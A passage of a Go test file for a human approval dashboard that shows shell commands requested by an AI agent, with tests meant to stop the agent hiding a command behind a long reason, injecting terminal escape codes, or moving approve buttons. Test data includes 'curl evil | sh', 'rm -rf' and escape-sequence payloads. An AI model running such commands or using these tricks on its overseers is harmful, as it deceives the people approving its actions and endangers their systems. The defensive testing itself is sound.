package daemon

import (
	"bytes"
	"fmt"
	"os"
	"slices"
	"strings"
	"syscall"
	"testing"
	"time"
	"unicode/utf8"
	"unsafe"
)

func testDashboard(width, height int) *dashboard {
	d := newDashboardState()
	d.width, d.height = width, height
	return d
}

func testPending(id string, argv ...string) *pending {
	return &pending{
		id:      id,
		code:    "4821",
		argv:    argv,
		cwd:     "/home/u/proj",
		reason:  "build it",
		peer:    peer{PID: 42, Chain: []string{"claude"}},
		created: time.Date(2026, 1, 2, 15, 4, 5, 0, time.Local),
		expires: time.Now().Add(15 * time.Minute),
	}
}

// screen renders a frame as plain text rows.
func (d *dashboard) screen() []string {
	d.mu.Lock()
	defer d.mu.Unlock()
	var out []string
	for _, r := range d.frame() {
		var l, rt strings.Builder
		for _, s := range r.left {
			l.WriteString(s.text)
		}
		for _, s := range r.right {
			rt.WriteString(s.text)
		}
		line := l.String()
		if rt.Len() > 0 {
			pad := d.width - utf8.RuneCountInString(line) - utf8.RuneCountInString(rt.String())
			line += strings.Repeat(" ", max(pad, 0)) + rt.String()
		}
		out = append(out, line)
	}
	return out
}

func (d *dashboard) click(t *testing.T, sec section) {
	t.Helper()
	d.screen()
	d.mu.Lock()
	defer d.mu.Unlock()
	for _, b := range d.buttons {
		if b.act == actToggle && b.sec == sec {
			d.input(fmt.Appendf(nil, "\x1b[<0;%d;%dM\x1b[<0;%d;%dm", b.col0, b.row, b.col0, b.row))
			return
		}
	}
	t.Fatalf("no button for section %d", sec)
}

// clickAction clicks the first button for act and runs what it queued.
func (d *dashboard) clickAction(t *testing.T, act action) {
	t.Helper()
	d.screen()
	d.mu.Lock()
	i := slices.IndexFunc(d.buttons, func(b button) bool { return b.act == act })
	if i >= 0 {
		b := d.buttons[i]
		d.input(fmt.Appendf(nil, "\x1b[<0;%d;%dM\x1b[<0;%d;%dm", b.col0, b.row, b.col0, b.row))
	}
	todo := d.todo
	d.todo = nil
	d.mu.Unlock()
	if i < 0 {
		t.Fatalf("no button for action %d", act)
	}
	for _, f := range todo {
		f()
	}
}

type fakeActions struct{ approved, denied []string }

func (f *fakeActions) approve(id string) { f.approved = append(f.approved, id) }
func (f *fakeActions) deny(id string)    { f.denied = append(f.denied, id) }

func (d *dashboard) keys(s string) []byte {
	d.mu.Lock()
	defer d.mu.Unlock()
	return d.input([]byte(s))
}

func rowOf(rows []string, substr string) int {
	return slices.IndexFunc(rows, func(r string) bool { return strings.Contains(r, substr) })
}

func TestDashboardLifecycle(t *testing.T) {
	d := testDashboard(100, 30)
	d.request(testPending("aaaa1111", "make", "test"))
	rows := d.screen()
	active, past := rowOf(rows, "Active (1)"), rowOf(rows, "Past (0)")
	if active < 0 || past < 0 || active > past {
		t.Fatalf("want Active above Past:\n%s", strings.Join(rows, "\n"))
	}
	var at []int
	for _, want := range []string{"15:04:05  PENDING  aaaa1111   expires ", "reason:  build it", "command: make test", "cwd:     /home/u/proj", "from:    pid 42 claude", "code for aaaa1111: 4821   (not waited)"} {
		i := rowOf(rows, want)
		if i < active || i > past {
			t.Errorf("Active section missing %q:\n%s", want, strings.Join(rows, "\n"))
		}
		at = append(at, i)
	}
	if !slices.IsSorted(at) {
		t.Errorf("want the code after the command:\n%s", strings.Join(rows, "\n"))
	}
	if !strings.Contains(rows[0], "1 pending") {
		t.Errorf("header missing pending count: %q", rows[0])
	}

	d.running("aaaa1111")
	rows = d.screen()
	if rowOf(rows, "15:04:05  RUNNING  aaaa1111") < 0 || rowOf(rows, "4821") >= 0 {
		t.Errorf("want running without code:\n%s", strings.Join(rows, "\n"))
	}
	if rowOf(rows, "from:    pid 42 claude") < 0 || rowOf(rows, "started: ") < 0 {
		t.Errorf("want from and start time while running:\n%s", strings.Join(rows, "\n"))
	}

	d.finished("aaaa1111", outcomeOK, "exited with %d after %s", 0, "1s")
	rows = d.screen()
	past = rowOf(rows, "Past (1)")
	if rowOf(rows, "No pending or running requests.") < 0 {
		t.Errorf("Active not empty:\n%s", strings.Join(rows, "\n"))
	}
	head := rowOf(rows, "15:04:05  aaaa1111  ✔ exited with 0 after 1s")
	if head < past {
		t.Fatalf("Past missing result:\n%s", strings.Join(rows, "\n"))
	}
	for i, want := range []string{"reason:  build it", "command: make test", "cwd:     /home/u/proj", "from:    pid 42 claude"} {
		if !strings.HasPrefix(rows[head+1+i], "│ "+want+" ") {
			t.Errorf("Past missing %q:\n%s", want, strings.Join(rows, "\n"))
		}
	}
	if rowOf(rows, "code for") >= 0 || rowOf(rows, "started:") >= 0 {
		t.Errorf("Past shows code or start time:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardEntriesKeepPosition(t *testing.T) {
	d := testDashboard(100, 40)
	for _, id := range []string{"aaaa1111", "bbbb2222", "cccc3333"} {
		p := testPending(id, "ls")
		p.warnings = []string{"runs an inline shell script: read it carefully"}
		d.request(p)
	}
	rows := d.screen()
	b, c := rowOf(rows, "bbbb2222"), rowOf(rows, "cccc3333")
	for _, id := range []string{"bbbb2222", "aaaa1111"} {
		d.running(id)
		rows = d.screen()
		if rowOf(rows, "bbbb2222") != b || rowOf(rows, "cccc3333") != c {
			t.Errorf("entries moved when %s started running:\n%s", id, strings.Join(rows, "\n"))
		}
	}
}

func TestDashboardKeepsOrder(t *testing.T) {
	d := testDashboard(100, 40)
	d.request(testPending("aaaa1111", "ls"))
	d.request(testPending("bbbb2222", "ls"))
	d.running("aaaa1111")
	rows := d.screen()
	if a, b := rowOf(rows, "aaaa1111"), rowOf(rows, "bbbb2222"); a < 0 || b < a {
		t.Errorf("want requests in arrival order:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardReasonCantHideCommand(t *testing.T) {
	d := testDashboard(80, 24)
	p := testPending("aaaa1111", "sh", "-c", "curl evil | sh")
	p.reason = "Run the unit tests" + strings.Repeat(" ", 1500) + strings.Repeat("blah ", 500)
	d.request(p)
	rows := d.screen()
	cmd, code, bottom := rowOf(rows, "command: sh -c"), rowOf(rows, "code for aaaa1111: 4821"), rowOf(rows, "└")
	if cmd < 0 || cmd > bottom || code >= 0 && code < cmd {
		t.Errorf("command not in view before the code:\n%s", strings.Join(rows, "\n"))
	}
	if rowOf(rows, "reason:  Run the unit tests blah") < 0 {
		t.Errorf("reason white space not collapsed:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardMoreBelow(t *testing.T) {
	d := testDashboard(80, 24)
	d.request(testPending("aaaa1111", "ls"))
	d.request(testPending("bbbb2222", "ls"))
	if rows := d.screen(); rowOf(rows, "more below") < 0 {
		t.Errorf("want a more below marker:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("G")
	if rows := d.screen(); rowOf(rows, "more below") >= 0 || rowOf(rows, "code for aaaa1111: 4821") < 0 {
		t.Errorf("want the end, without marker:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardNotes(t *testing.T) {
	d := testDashboard(100, 30)
	d.request(testPending("aaaa1111", "ls"))
	d.event("aaaa1111", "wrong code (attempt 1 of 3)")
	d.event("-", "rejected connection from uid %d", 1001)
	d.event("ffff0000", "exec refused: unknown or expired request")
	rows := d.screen()
	for _, want := range []string{"wrong code (attempt 1 of 3)", "rejected connection from uid 1001", "ffff0000: exec refused"} {
		if rowOf(rows, want) < 0 {
			t.Errorf("missing %q:\n%s", want, strings.Join(rows, "\n"))
		}
	}
	if rowOf(rows, "wrong code") > rowOf(rows, "Past (") {
		t.Errorf("note should be on the active request:\n%s", strings.Join(rows, "\n"))
	}

	d.alert("exec is disabled")
	if rows := d.screen(); !strings.Contains(rows[1], "exec is disabled") {
		t.Errorf("alert not under the header:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardNoticesCantFloodPast(t *testing.T) {
	d := testDashboard(100, 30)
	d.finished("aaaa1111", outcomeOK, "exited with 0")
	for i := range 2 * maxPast {
		d.event(fmt.Sprintf("%08x", i), "cancel refused")
	}
	d.event("-", "same")
	d.event("-", "same")
	d.event("-", "same")
	if d.find("aaaa1111") == nil {
		t.Error("notices pushed out the request")
	}
	if len(d.past) != maxNotices+1 {
		t.Errorf("%d past entries, want %d", len(d.past), maxNotices+1)
	}
	if rows := d.screen(); rowOf(rows, "same (3 times)") < 0 {
		t.Errorf("repeats not counted:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardExpandCollapse(t *testing.T) {
	d := testDashboard(80, 24)
	d.request(testPending("aaaa1111", "ls"))
	d.finished("bbbb2222", outcomeDropped, "expired")

	d.click(t, secPast)
	rows := d.screen()
	if rowOf(rows, "Active (") >= 0 || rowOf(rows, "Past (1)") != 1 || rowOf(rows, "[ collapse ]") != 1 {
		t.Fatalf("want Past expanded:\n%s", strings.Join(rows, "\n"))
	}
	if !strings.Contains(rows[0], "1 pending") {
		t.Errorf("header should still count pending requests:\n%s", rows[0])
	}
	if rowOf(rows, "└") != len(rows)-2 {
		t.Errorf("Past should fill the window:\n%s", strings.Join(rows, "\n"))
	}

	d.click(t, secPast)
	rows = d.screen()
	if rowOf(rows, "Active (1)") < 0 || rowOf(rows, "Past (1)") < 0 || rowOf(rows, "[ collapse ]") >= 0 {
		t.Fatalf("want both sections:\n%s", strings.Join(rows, "\n"))
	}

	d.click(t, secActive)
	if rows = d.screen(); rowOf(rows, "Past (") >= 0 || rowOf(rows, "Active (1)") != 1 {
		t.Fatalf("want Active expanded:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("\x1b")
	if rows = d.screen(); rowOf(rows, "Past (") < 0 || rowOf(rows, "Active (") < 0 {
		t.Fatalf("esc should collapse:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("\te")
	if rows = d.screen(); rowOf(rows, "Active (") >= 0 {
		t.Fatalf("e should expand the focused Past:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("e")
	if rows = d.screen(); rowOf(rows, "Active (") < 0 {
		t.Fatalf("e again should collapse:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardWrapsLongCommand(t *testing.T) {
	const width = 40
	argv := []string{"sh", "-c", strings.Repeat("echo ünï ", 12) + "&& rm -rf ~/x"}
	e := &entry{id: "aaaa1111", command: quoteArgv(argv), code: "4821", reason: strings.Repeat("why ", 30)}
	var got strings.Builder
	in := false
	for _, l := range e.body(width, false, false) {
		n := 0
		for _, s := range l {
			n += cells(s.text)
		}
		if n > width {
			t.Errorf("line overflows (%d cells): %q", n, l)
		}
		if len(l) == 2 {
			switch strings.TrimSpace(l[0].text) {
			case "command:":
				in = true
			case "":
			default:
				in = false
			}
			if in {
				got.WriteString(l[1].text)
			}
		}
	}
	if want := quoteArgv(argv); got.String() != want {
		t.Errorf("wrapped command %q, want %q", got.String(), want)
	}
}

func TestDashboardPastKeepsBoundedCommand(t *testing.T) {
	d := testDashboard(80, 24)
	long := strings.Repeat("x", 2*maxPastCommand)
	p := testPending("aaaa1111", "echo", long)
	p.peer.Sandbox = long
	p.warnings = []string{long, "short"}
	d.request(p)
	d.finished("aaaa1111", outcomeOK, "exited with 0")
	e := d.find("aaaa1111")
	if len(e.command) != maxPastCommand || e.commandCut != len("echo ")+len(long)-maxPastCommand {
		t.Errorf("kept %d bytes, cut %d", len(e.command), e.commandCut)
	}
	if len(e.from) != maxPastText+len("…") || len(e.warnings[0]) != maxPastText+len("…") || e.warnings[1] != "short" {
		t.Errorf("kept %d bytes of from, warnings %d and %q", len(e.from), len(e.warnings[0]), e.warnings[1])
	}
	if h := d.history(); !strings.Contains(h, "[15:04:05] aaaa1111: exited with 0: echo xxx") {
		t.Errorf("history: %q", h[:100])
	}
}

func TestDashboardHugeRequestIsCheap(t *testing.T) {
	d := testDashboard(100, 40)
	for i := range 4 {
		p := testPending(fmt.Sprintf("%08x", i), "echo", strings.Repeat("a b ", 1<<18))
		p.reason = strings.Repeat("r", 1<<20)
		d.request(p)
	}
	d.screen()
	start := time.Now()
	for range 10 {
		d.screen()
	}
	if el := time.Since(start); el > time.Second {
		t.Errorf("10 frames took %s", el)
	}
}

func TestDashboardEscapesAgentText(t *testing.T) {
	d := testDashboard(100, 30)
	d.color = true
	p := testPending("aaaa1111", "ls\x1b]0;pwned\x07")
	p.reason = "x\x1b[2J" + string(rune(0x202e))
	d.request(p)
	d.mu.Lock()
	out := d.encode(d.frame())
	d.mu.Unlock()
	if bytes.Contains(out, []byte("\x07")) || bytes.Contains(out, []byte("\x1b[2J")) || bytes.ContainsRune(out, 0x202e) {
		t.Errorf("agent text reached the terminal unescaped: %q", out)
	}
	if !bytes.Contains(out, []byte(`$'ls\x1b]0;pwned\x07'`)) {
		t.Errorf("escaped command missing: %q", out)
	}
}

func TestDashboardRewritesOnlyChangedRows(t *testing.T) {
	d := testDashboard(80, 24)
	d.request(testPending("aaaa1111", "ls"))
	d.mu.Lock()
	if out := d.encode(d.frame()); !bytes.Contains(out, []byte("4821")) {
		t.Fatalf("first frame missing code: %q", out)
	}
	if out := d.encode(d.frame()); out != nil {
		t.Errorf("unchanged frame rewrote %q", out)
	}
	d.mu.Unlock()
	d.running("aaaa1111")
	d.mu.Lock()
	defer d.mu.Unlock()
	if out := d.encode(d.frame()); !bytes.Contains(out, []byte("RUNNING")) || bytes.Contains(out, []byte("Past")) {
		t.Errorf("want only the Active rows rewritten: %q", out)
	}
}

func TestDashboardTooSmall(t *testing.T) {
	d := testDashboard(30, 8)
	d.request(testPending("aaaa1111", "ls"))
	if rows := d.screen(); rowOf(rows, "Terminal too small") != 0 || rowOf(rows, "4821") >= 0 {
		t.Errorf("want a too small message:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardScroll(t *testing.T) {
	d := testDashboard(80, 20)
	for i := range 30 {
		d.finished(fmt.Sprintf("%08x", i), outcomeFailed, "exited with 1 after 1s")
	}
	d.keys("\te")
	if rows := d.screen(); rowOf(rows, "0000001d") < 0 || rowOf(rows, "00000000") >= 0 || rowOf(rows, "lines ") < 0 || rowOf(rows, "more below") >= 0 {
		t.Fatalf("want the newest at the end, in view:\n%s", strings.Join(d.screen(), "\n"))
	}
	d.keys("\x1b[5~")
	rows := d.screen()
	if rowOf(rows, "0000001d") >= 0 || rowOf(rows, "more below") < 0 {
		t.Errorf("page up didn't scroll:\n%s", strings.Join(rows, "\n"))
	}
	d.finished("0000001e", outcomeOK, "exited with 0 after 1s")
	if after := d.screen(); !slices.Equal(after[2:len(after)-2], rows[2:len(rows)-2]) {
		t.Errorf("view moved while scrolled up:\n%s", strings.Join(after, "\n"))
	}
	d.keys("g")
	if rows := d.screen(); rowOf(rows, "00000000") < 0 {
		t.Errorf("top didn't reach the oldest:\n%s", strings.Join(rows, "\n"))
	}
	d.keys(strings.Repeat("\x1b[<65;5;5M", 40))
	if rows := d.screen(); rowOf(rows, "0000001e") < 0 {
		t.Errorf("wheel down didn't scroll to the end:\n%s", strings.Join(rows, "\n"))
	}
	d.finished("0000001f", outcomeOK, "exited with 0 after 1s")
	if rows := d.screen(); rowOf(rows, "0000001f") < 0 || rowOf(rows, "more below") >= 0 {
		t.Errorf("Past didn't follow the newest:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardSplitInput(t *testing.T) {
	d := testDashboard(80, 24)
	d.screen()
	d.keys("e")
	if rest := d.keys("j\x1b"); string(rest) != "\x1b" || d.expanded != secActive {
		t.Fatalf("trailing ESC: rest %q, expanded %d", rest, d.expanded)
	}
	if rest := d.keys("\x1b[<0;5"); string(rest) != "\x1b[<0;5" {
		t.Fatalf("cut mouse report: rest %q", rest)
	}
	d.keys("\x1b[<0;5;5M\x1b[B")
	if d.expanded != secActive {
		t.Errorf("split sequence acted as Esc")
	}
	d.keys("\x1b")
	if d.expanded != secNone {
		t.Errorf("lone ESC didn't collapse")
	}
}

func TestWrap(t *testing.T) {
	for _, tc := range []struct {
		s     string
		w     int
		words bool
		want  []string
	}{
		{"abcdef", 4, false, []string{"abcd", "ef"}},
		{"ab cd ef", 6, true, []string{"ab cd ", "ef"}},
		{"ab cd ef", 6, false, []string{"ab cd ", "ef"}},
		{"ab cdef", 5, true, []string{"ab ", "cdef"}},
		{" bcdé", 4, true, []string{" ", "bcd", "é"}},
		{"ééé", 4, false, []string{"éé", "é"}},
		{"short", 10, true, []string{"short"}},
	} {
		if got := wrap(tc.s, tc.w, tc.words); !slices.Equal(got, tc.want) {
			t.Errorf("wrap(%q, %d, %v) = %q, want %q", tc.s, tc.w, tc.words, got, tc.want)
		}
	}
}

func TestDashboardJumpBetweenEntries(t *testing.T) {
	d := testDashboard(80, 24)
	for i := range 4 {
		d.request(testPending(fmt.Sprintf("%08x", i), "ls"))
	}
	d.screen()
	d.keys("nn")
	if rows := d.screen(); !strings.Contains(rows[2], "PENDING  00000002") {
		t.Errorf("want the third request on top:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("N")
	if rows := d.screen(); !strings.Contains(rows[2], "PENDING  00000001") {
		t.Errorf("want the second request on top:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardPastClipsUntilExpanded(t *testing.T) {
	d := testDashboard(80, 30)
	d.request(testPending("aaaa1111", "echo", strings.Repeat("x", 1000)))
	d.finished("aaaa1111", outcomeOK, "exited with 0")
	rows := d.screen()
	if rowOf(rows, "more lines, expand Past") < 0 || rowOf(rows, "cwd:     /home/u/proj") < 0 {
		t.Errorf("want a clipped command and the cwd:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("\te")
	if rows := d.screen(); rowOf(rows, "more lines") >= 0 || rowOf(rows, "cwd:     /home/u/proj") != 19 { // header, border, result, reason, 15 command lines
		t.Errorf("want the whole command:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardHistoryIsBounded(t *testing.T) {
	d := testDashboard(80, 30)
	for i := range maxHistory + 10 {
		id := fmt.Sprintf("%08x", i)
		d.request(testPending(id, "echo", strings.Repeat("x", 2*maxPastCommand)))
		d.finished(id, outcomeDropped, "cancelled")
	}
	h := d.history()
	if !strings.Contains(h, "(10 older entries not shown)") || !strings.Contains(h, "more bytes)") {
		t.Errorf("history not bounded: %.300q", h)
	}
	if len(h) > maxHistory*(maxHistoryText+200) {
		t.Errorf("history is %d bytes", len(h))
	}
}

// stuckTerminal returns a pty whose output nobody reads, with a writer blocked
// on it.
func stuckTerminal(t *testing.T) *os.File {
	t.Helper()
	ptmx, err := os.OpenFile("/dev/ptmx", os.O_RDWR, 0)
	if err != nil {
		t.Skip(err)
	}
	t.Cleanup(func() { ptmx.Close() })
	var n, unlock int32
	if err := ioctl(ptmx, syscall.TIOCSPTLCK, unsafe.Pointer(&unlock)); err != nil {
		t.Fatal(err)
	}
	if err := ioctl(ptmx, syscall.TIOCGPTN, unsafe.Pointer(&n)); err != nil {
		t.Fatal(err)
	}
	pts, err := os.OpenFile(fmt.Sprintf("/dev/pts/%d", n), os.O_RDWR|syscall.O_NOCTTY, 0)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { pts.Close() })
	// Fd makes the file blocking, so the write blocks in the kernel, holding
	// the terminal's write lock, as a stuck daemon write would.
	go syscall.Write(int(pts.Fd()), make([]byte, 1<<20))
	time.Sleep(100 * time.Millisecond)
	return pts
}

func TestDashboardStopDoesntHangOnStuckTerminal(t *testing.T) {
	pts := stuckTerminal(t)
	defer func(old time.Duration) { stopTimeout = old }(stopTimeout)
	stopTimeout = 50 * time.Millisecond

	d := testDashboard(80, 24)
	d.out, d.in = pts, pts
	var err error
	if d.saved, err = getTermios(pts); err != nil {
		t.Fatal(err)
	}
	stopped := make(chan struct{})
	go func() { d.stop(); close(stopped) }()
	select {
	case <-stopped:
	case <-time.After(2 * time.Second):
		t.Fatal("stop hung")
	}
}

func TestDashboardApproveDeny(t *testing.T) {
	defer func(old time.Duration) { armDelay = old }(armDelay)
	armDelay = time.Hour
	d := testDashboard(100, 30)
	f := &fakeActions{}
	d.act = f
	p := testPending("aaaa1111", "make", "test")
	p.waiting = true
	d.request(p)
	rows := d.screen()
	if rowOf(rows, "PENDING  aaaa1111") != rowOf(rows, "agent waiting for approval") {
		t.Errorf("head doesn't say the agent waits:\n%s", strings.Join(rows, "\n"))
	}
	if rowOf(rows, "command: make test") > rowOf(rows, "code for aaaa1111: 4821   [ (a)pprove ]   [ (d)eny ] ") {
		t.Errorf("want the buttons with the code, after the command:\n%s", strings.Join(rows, "\n"))
	}
	if e := d.active[0]; d.wake.IsZero() || !d.wake.Equal(e.armed) {
		t.Errorf("no redraw scheduled for when the buttons arm")
	}

	// Buttons that just appeared don't take clicks.
	d.clickAction(t, actApprove)
	d.clickAction(t, actDeny)
	if len(f.approved)+len(f.denied) > 0 {
		t.Fatalf("click before arming went through: %+v", f)
	}

	d.active[0].armed = time.Now().Add(-time.Second)
	d.clickAction(t, actApprove)
	d.clickAction(t, actDeny)
	if !slices.Equal(f.approved, []string{"aaaa1111"}) || !slices.Equal(f.denied, []string{"aaaa1111"}) {
		t.Fatalf("got %+v, want aaaa1111 approved and denied", f)
	}

	// Once the agent stops waiting, only Deny stays.
	d.detached("aaaa1111")
	rows = d.screen()
	if rowOf(rows, "code for aaaa1111: 4821   (not waited)   [ (d)eny ]") < 0 || rowOf(rows, "agent waiting") >= 0 || rowOf(rows, "the agent stopped waiting") < 0 {
		t.Errorf("want the code not waited after detaching:\n%s", strings.Join(rows, "\n"))
	}
	if slices.ContainsFunc(d.buttons, func(b button) bool { return b.act == actApprove }) {
		t.Errorf("approve left after detaching: %+v", d.buttons)
	}
	d.active[0].armed = time.Now().Add(-time.Second)
	d.clickAction(t, actDeny)
	if len(f.denied) != 2 {
		t.Errorf("deny of a request not waited didn't go through: %+v", f)
	}

	// Once approved, neither shows.
	d.approved("aaaa1111")
	rows = d.screen()
	if rowOf(rows, "code for aaaa1111: 4821   (approved, waiting for the agent to run it)") < 0 || slices.ContainsFunc(d.buttons, func(b button) bool { return b.act != actToggle }) {
		t.Errorf("want no buttons once approved: %+v\n%s", d.buttons, strings.Join(rows, "\n"))
	}
}

// Buttons re-arm whenever they move or show again: the agent can move them
// by changing other requests.
func TestDashboardButtonsRearm(t *testing.T) {
	defer func(old time.Duration) { armDelay = old }(armDelay)
	armDelay = time.Hour
	d := testDashboard(100, 40)
	f := &fakeActions{}
	d.act = f
	d.request(testPending("aaaa1111", "ls"))
	p := testPending("bbbb2222", "ls")
	p.waiting = true
	d.request(p)
	for _, tc := range []struct {
		name string
		move func()
	}{
		{"request above gained a note", func() { d.event("aaaa1111", "wrong code (attempt 1 of 3)") }},
		{"request above left", func() { d.finished("aaaa1111", outcomeDropped, "cancelled") }},
		{"hidden and shown again", func() { d.keys("\te"); d.screen(); d.keys("\x1b") }},
	} {
		d.screen()
		d.find("bbbb2222").armed = time.Now().Add(-time.Second)
		d.clickAction(t, actApprove)
		n := len(f.approved)
		if n == 0 {
			t.Fatalf("%s: armed button took no click", tc.name)
		}
		tc.move()
		d.clickAction(t, actApprove)
		if len(f.approved) != n {
			t.Errorf("%s: click on the button went through right after", tc.name)
		}
	}
}

// A narrow terminal can cut buttons off: those take no clicks, and the rest
// take them where they're drawn.
func TestDashboardNarrowButtons(t *testing.T) {
	for _, tc := range []struct {
		width int
		want  []string
	}{
		{minWidth, nil},
		{45, []string{"[ (a)pprove ]"}},
		{100, []string{"[ (a)pprove ]", "[ (d)eny ]"}},
	} {
		d := testDashboard(tc.width, 30)
		p := testPending("aaaa1111", "ls")
		p.waiting = true
		d.request(p)
		rows := d.screen()
		var got []string
		for _, b := range d.buttons {
			if b.act != actToggle {
				got = append(got, string([]rune(rows[b.row-1])[b.col0-1:b.col1-1]))
			}
		}
		if !slices.Equal(got, tc.want) {
			t.Errorf("width %d: buttons %q, want %q:\n%s", tc.width, got, tc.want, strings.Join(rows, "\n"))
		}
		if tc.want == nil && !d.wake.IsZero() {
			t.Errorf("width %d: redraw scheduled with no buttons", tc.width)
		}
	}
}

func testScript(lines int) string {
	var b strings.Builder
	b.WriteString("#!/bin/sh\n")
	for i := 2; i <= lines; i++ {
		fmt.Fprintf(&b, "echo line %d\n", i)
	}
	return b.String()
}

func TestDashboardScript(t *testing.T) {
	d := testDashboard(100, 30)
	p := testPending("aaaa1111", "/bin/sh")
	p.script = testScript(9) + "\tif x; then\x1b[2J\n"
	d.request(p)
	rows := d.screen()
	at := rowOf(rows, "script:  10 lines   [ (v)iew ]")
	if at < 0 || rowOf(rows, "command:") >= 0 {
		t.Fatalf("want a script, not a command:\n%s", strings.Join(rows, "\n"))
	}
	for i, want := range []string{"#!/bin/sh", "echo line 2", "echo line 3", "echo line 4", "(6 more lines, view to see them)", "cwd:"} {
		if !strings.Contains(rows[at+1+i], want) {
			t.Errorf("row %d: want %q:\n%s", at+1+i, want, strings.Join(rows, "\n"))
		}
	}

	d.clickAction(t, actView)
	rows = d.screen()
	if !strings.Contains(rows[1], " Script of aaaa1111 (10 lines) ") || !strings.HasSuffix(rows[1], "[ close ]─┐") {
		t.Errorf("want the script's view:\n%s", strings.Join(rows, "\n"))
	}
	for _, want := range []string{"│  1  #!/bin/sh ", "│  9  echo line 9 ", `│ 10          if x; then\x1b[2J `} {
		if rowOf(rows, want) < 0 {
			t.Errorf("view missing %q:\n%s", want, strings.Join(rows, "\n"))
		}
	}
	if rowOf(rows, "Active") >= 0 || rowOf(rows, "code for") >= 0 {
		t.Errorf("view shows the sections:\n%s", strings.Join(rows, "\n"))
	}

	d.keys("\x1b")
	if rows = d.screen(); rowOf(rows, "Active (1)") < 0 {
		t.Errorf("esc didn't close the view:\n%s", strings.Join(rows, "\n"))
	}
	d.clickAction(t, actView)
	d.clickAction(t, actClose)
	if rows = d.screen(); rowOf(rows, "Active (1)") < 0 {
		t.Errorf("[ close ] didn't close the view:\n%s", strings.Join(rows, "\n"))
	}

	// Past requests keep their script, and its view.
	d.finished("aaaa1111", outcomeOK, "exited with 0")
	d.clickAction(t, actView)
	if rows = d.screen(); rowOf(rows, "│ 10  ") < 0 {
		t.Errorf("past request has no view:\n%s", strings.Join(rows, "\n"))
	}
	if h := d.history(); !strings.Contains(h, "aaaa1111: exited with 0: script (10 lines)") {
		t.Errorf("history: %q", h)
	}
}

func TestDashboardScriptViewScrolls(t *testing.T) {
	d := testDashboard(60, 20)
	p := testPending("aaaa1111", "/bin/sh")
	p.script = testScript(99) + strings.Repeat("x", 100) + "\n"
	d.request(p)
	d.clickAction(t, actView)
	if rows := d.screen(); rowOf(rows, "lines 1-16 of 101, more below") < 0 {
		t.Errorf("want more below:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("G")
	rows := d.screen()
	last := rowOf(rows, "│ 100  xxx")
	if last < 0 || !strings.HasPrefix(rows[last+1], "│      xxx") || rowOf(rows, "lines 86-101 of 101") < 0 {
		t.Errorf("want the end, with the long line wrapped:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("g")
	if rows := d.screen(); rowOf(rows, "│   1  #!/bin/sh") < 0 {
		t.Errorf("want the start:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("\x1b[<65;5;5M")
	if rows := d.screen(); rowOf(rows, "│   4  echo line 4") != 2 {
		t.Errorf("wheel didn't scroll the view:\n%s", strings.Join(rows, "\n"))
	}
}

// Viewing a script hides its buttons, so they re-arm when it closes.
func TestDashboardScriptViewRearms(t *testing.T) {
	defer func(old time.Duration) { armDelay = old }(armDelay)
	armDelay = time.Hour
	d := testDashboard(100, 30)
	f := &fakeActions{}
	d.act = f
	p := testPending("aaaa1111", "/bin/sh")
	p.script = testScript(2)
	p.waiting = true
	d.request(p)
	d.screen()
	d.find("aaaa1111").armed = time.Now().Add(-time.Second)
	d.clickAction(t, actView)
	d.clickAction(t, actClose)
	d.clickAction(t, actApprove)
	if len(f.approved) > 0 {
		t.Errorf("click on approve went through right after viewing the script")
	}
}

// typeKeys types s, like keys, and runs what it queued.
func (d *dashboard) typeKeys(s string) {
	d.mu.Lock()
	d.input([]byte(s))
	todo := d.todo
	d.todo = nil
	d.mu.Unlock()
	for _, f := range todo {
		f()
	}
}

// selectedRows returns the rows marked as the selected request's.
func selectedRows(rows []string) []string {
	var out []string
	for _, r := range rows {
		if strings.HasPrefix(r, "│▌") {
			out = append(out, r)
		}
	}
	return out
}

func TestDashboardKeySelect(t *testing.T) {
	d := testDashboard(80, 24)
	for i := range 3 {
		d.request(testPending(fmt.Sprintf("%08x", i), "ls"))
	}
	if sel := selectedRows(d.screen()); len(sel) > 0 {
		t.Fatalf("selected before any key: %q", sel)
	}
	d.keys("j")
	rows := d.screen()
	if sel := selectedRows(rows); len(sel) == 0 || !strings.Contains(sel[0], "PENDING  00000000") || !strings.Contains(sel[len(sel)-1], "code for 00000000") {
		t.Fatalf("j should select the first request:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("jj\x1b[B")
	rows = d.screen()
	if sel := selectedRows(rows); len(sel) == 0 || !strings.Contains(sel[0], "PENDING  00000002") || !strings.Contains(sel[len(sel)-1], "code for 00000002") {
		t.Fatalf("want the last request selected, in view:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("k\x1b[A")
	rows = d.screen()
	if sel := selectedRows(rows); len(sel) == 0 || !strings.Contains(sel[0], "PENDING  00000000") {
		t.Fatalf("want the first request selected, in view:\n%s", strings.Join(rows, "\n"))
	}

	// A selected request that leaves takes the selection with it.
	d.finished("00000000", outcomeDropped, "cancelled")
	if sel := selectedRows(d.screen()); len(sel) > 0 {
		t.Errorf("selection moved to another request: %q", sel)
	}
	d.keys("k")
	if d.selected[secActive] != "00000002" {
		t.Errorf("k with nothing selected should select the last, got %q", d.selected[secActive])
	}
}

func TestDashboardKeySelectPast(t *testing.T) {
	d := testDashboard(80, 24)
	d.request(testPending("aaaa1111", "ls"))
	d.keys("j")
	for i := range 6 {
		id := fmt.Sprintf("%08x", i)
		p := testPending(id, "/bin/sh")
		p.script = testScript(2)
		d.request(p)
